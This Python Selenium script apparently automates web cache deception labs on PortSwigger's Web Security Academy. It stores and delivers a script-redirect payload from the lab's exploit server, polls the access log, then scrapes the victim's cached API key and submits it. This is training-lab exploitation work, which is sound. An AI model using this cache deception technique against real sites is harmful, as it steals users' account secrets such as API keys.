import re
import sys
import time
import pyautogui
from urllib.parse import urljoin

from selenium import webdriver
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver.common.by import By
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.support.ui import WebDriverWait

def highlight_element(driver, element, label):
    driver.execute_script(
        "arguments[0].scrollIntoView({block: 'center', behavior: 'smooth'});"
        "arguments[0].style.outline = '4px solid #ff3b30';"
        "arguments[0].style.outlineOffset = '4px';"
        "arguments[0].style.backgroundColor = 'rgba(255, 235, 59, 0.25)';",
        element,
    )
    print(f"Highlighted: {label}")
    time.sleep(0.5)

def click_visibly(driver, element, label):
    highlight_element(driver, element, label)
    ActionChains(driver).move_to_element(element).pause(0.5).click().perform()
    print(f"Clicked: {label}")

def main(LAB=1, lab_id=None, uuid="exploit", page_to_be_cached="https://YOUR-LAB-ID.web-security-academy.net/my-account/wcd.js", exploit=True, soluzione:str=""):
    if len(sys.argv) != 2 and not lab_id:
        print(f"Usage: python {sys.argv[0]} LAB_ID")
        return 0

    if lab_id is None:
        lab_id = sys.argv[1].strip()
    if not re.fullmatch(r"[a-zA-Z0-9-]+", lab_id):
        print("LAB_ID must contain only letters, numbers, and hyphens.")
        return 1

    url = f"https://{lab_id}.web-security-academy.net/"
    driver = webdriver.Chrome()
    driver.set_window_size(800, 600)
    driver.set_window_position(670, 355)

    if exploit:
        try:
            driver.get(url)
            print(f"Opened: {driver.current_url}")
            print(f"Page title: {driver.title}")
            go_to = WebDriverWait(driver, 10).until(
                EC.element_to_be_clickable(
                    (
                        By.XPATH,
                        "//*[self::a or self::button or @role='button']"
                        "[contains(normalize-space(.), 'Go to exploit server')]",
                    )
                )
            )
            original_handles = set(driver.window_handles)
            original_url = driver.current_url
            click_visibly(driver, go_to, "Go to exploit server")

            WebDriverWait(driver, 10).until(
                lambda browser: (
                    browser.current_url != original_url
                    or set(browser.window_handles) != original_handles
                )
            )
            new_handles = [
                handle
                for handle in driver.window_handles
                if handle not in original_handles
            ]
            if new_handles:
                driver.switch_to.window(new_handles[-1])

            print(f"Exploit Server page: {driver.current_url}")

            file_input = driver.find_element(By.NAME, "responseFile")
            highlight_element(driver, file_input, "File input")
            ActionChains(driver).move_to_element(file_input).click().perform()
            file_input.clear()
            
            file = f'/{uuid}'
            
            file_input.send_keys(file)
            print(f"Replaced the File input contents with {file}.")

            time.sleep(3)  # Wait for the textarea to update before clicking the store button

            body_textarea = WebDriverWait(driver, 10).until(
                EC.element_to_be_clickable(
                    (
                        By.XPATH,
                        "//label[normalize-space(.)='Body:' or normalize-space(.)='Body']"
                        "/following::textarea[1]",
                    )
                )
            )
            highlight_element(driver, body_textarea, "Body textarea")
            ActionChains(driver).move_to_element(body_textarea).click().perform()
            body_textarea.clear()

            if LAB != 1:
                if ".carlito" in page_to_be_cached:
                    page_to_be_cached=page_to_be_cached.replace(".carlito", ";carlito")
            if "YOUR-LAB-ID" in page_to_be_cached:
                page_to_be_cached=page_to_be_cached.replace("YOUR-LAB-ID", lab_id)
            
            body = f'<script>document.location="{page_to_be_cached}"</script>'
            
            body_textarea.send_keys(body)
            print(f"Replaced the Body textarea contents with {body}.")

            time.sleep(3)  # Wait for the textarea to update before clicking the store button

            ########## STORE BUTTON CLICKING ########
            # submit_solution = WebDriverWait(driver, 10).until(
            #     EC.element_to_be_clickable(
            #         (
            #             By.XPATH,
            #             "//*[self::a or self::button or @role='button']"
            #             "[contains(normalize-space(.), 'Store')]",
            #         )
            #     )
            # )
            # click_visibly(driver, submit_solution, "Store")

            # time.sleep(3)  # Wait for the page to update after storing the exploit

            ########. DELIVER BUTTON CLICKING ########
            deliver_exploit = WebDriverWait(driver, 10).until(
                EC.element_to_be_clickable(
                    (
                        By.XPATH,
                        "//*[self::a or self::button or @role='button']"
                        "[contains(normalize-space(.), 'Deliver exploit to victim')]",
                    )
                )
            )
            click_visibly(driver, deliver_exploit, "Deliver exploit to victim")

            print("exploit delivered to victim at time: ", time.strftime("%Y-%m-%d %H:%M:%S", time.localtime()))

            time.sleep(3)  # Wait for the page to update after delivering the exploit

            ## ORA POTREI PROVARE A METTERMI IN ATTESA SULL'ACCESS LOG E REFRESHARE LA PAGINA FINO A QUANDO NON VEDO CHE IL VITTIMA HA ESEGUITO L'EXPLOIT

            log = WebDriverWait(driver, 10).until(
                EC.element_to_be_clickable(
                    (
                        By.XPATH,
                        "//*[self::a or self::button or @role='button']"
                        "[contains(normalize-space(.), 'Access log')]",
                    )
                )
            )
            click_visibly(driver, log, "Access log")

            time.sleep(1)  # Wait for the access log page to load

            log_url = urljoin(driver.current_url, "/log")
            driver.get(log_url)

            time.sleep(2)  # Wait for the access log page to load

            # 2. Continua a fare refresh finché non compare una nuova occorrenza di GET /exploit/
            found = False
            while not found:
                time.sleep(2)
                driver.refresh()

                pre_element = WebDriverWait(driver, 10).until(
                    EC.presence_of_element_located((By.CSS_SELECTOR, "pre.container"))
                )
                log_text = pre_element.text

                if log_text.count(f'"GET /{uuid}/') > 0:
                    print(f"Trovato GET /{uuid}/ nel log!")
                    found = True
                    

            print("closing the browser in 1 seconds...")
            time.sleep(1)
        except:
            print("not reachable")
            return 0
        finally:
            driver.quit()
    
    else: # exploit false significa visitare la pagina "in cache"
        try:
            if LAB!=1:
                if "/carlito" in page_to_be_cached:
                    page_to_be_cached=page_to_be_cached.replace("/carlito", ";carlito")
            if "YOUR-LAB-ID" in page_to_be_cached:
                page_to_be_cached=page_to_be_cached.replace("YOUR-LAB-ID", lab_id)
                
            driver.get(page_to_be_cached)
            print(f"Opened: {driver.current_url}")
            print(f"Page title: {driver.title}")
            time.sleep(3)  # Wait for the page to load

            if not soluzione or soluzione.strip() == "":
                print("No solution provided for submission.\nTrying to retrieve from the page")
                try:
                    api_div = WebDriverWait(driver, 10).until(
                        EC.presence_of_element_located(
                            (
                                By.XPATH,
                                "//div[@id='account-content']//div[contains(., 'Your API Key"
                                " is:')]",
                            )
                        )
                    )

                    driver.execute_script(
                        """
                        arguments[0].scrollIntoView({block: 'center'});
                        arguments[0].style.border = '3px solid red';
                        arguments[0].style.backgroundColor = '#fff3cd';
                        arguments[0].style.color = '#000000';
                        arguments[0].style.padding = '8px';
                        arguments[0].style.fontWeight = 'bold';
                    """,
                        api_div,
                    )
    
                    # 2. Estrae solo il valore dopo i due punti e rimuove eventuali spazi
                    soluzione = api_div.text.split(":", 1)[1].strip()
    
                    print(f"API Key estratta: {soluzione}")
                except:
                    print("apikey non trovata in pagina")
                    return 0

            go_to = WebDriverWait(driver, 10).until(
                EC.element_to_be_clickable(
                    (
                        By.XPATH,
                        "//*[self::a or self::button or @role='button']"
                        "[contains(normalize-space(.), 'Submit solution')]",
                    )
                )
            )

            original_handles = set(driver.window_handles)
            original_url = driver.current_url
            click_visibly(driver, go_to, "Submit solution")

            alert = WebDriverWait(driver, 10).until(EC.alert_is_present())
            print(f"Testo dell'alert: {alert.text}")

            time.sleep(2)  
            pyautogui.write(soluzione, interval=0.05)

            time.sleep(1.5)  

            pyautogui.press("enter")

            time.sleep(4)
        except:
            print("Problemi!")
            return 0
        finally:
            driver.quit()

    return 1

if __name__ == "__main__":
    sys.exit(main(LAB=2, lab_id="0aa600970477e047803e035e00140013", uuid="exploit", page_to_be_cached="https://0aa600970477e047803e035e00140013.web-security-academy.net/my-account;abd.js", exploit=True, soluzione="soluzione di prova"))  # For testing purposes, you can provide a solution here
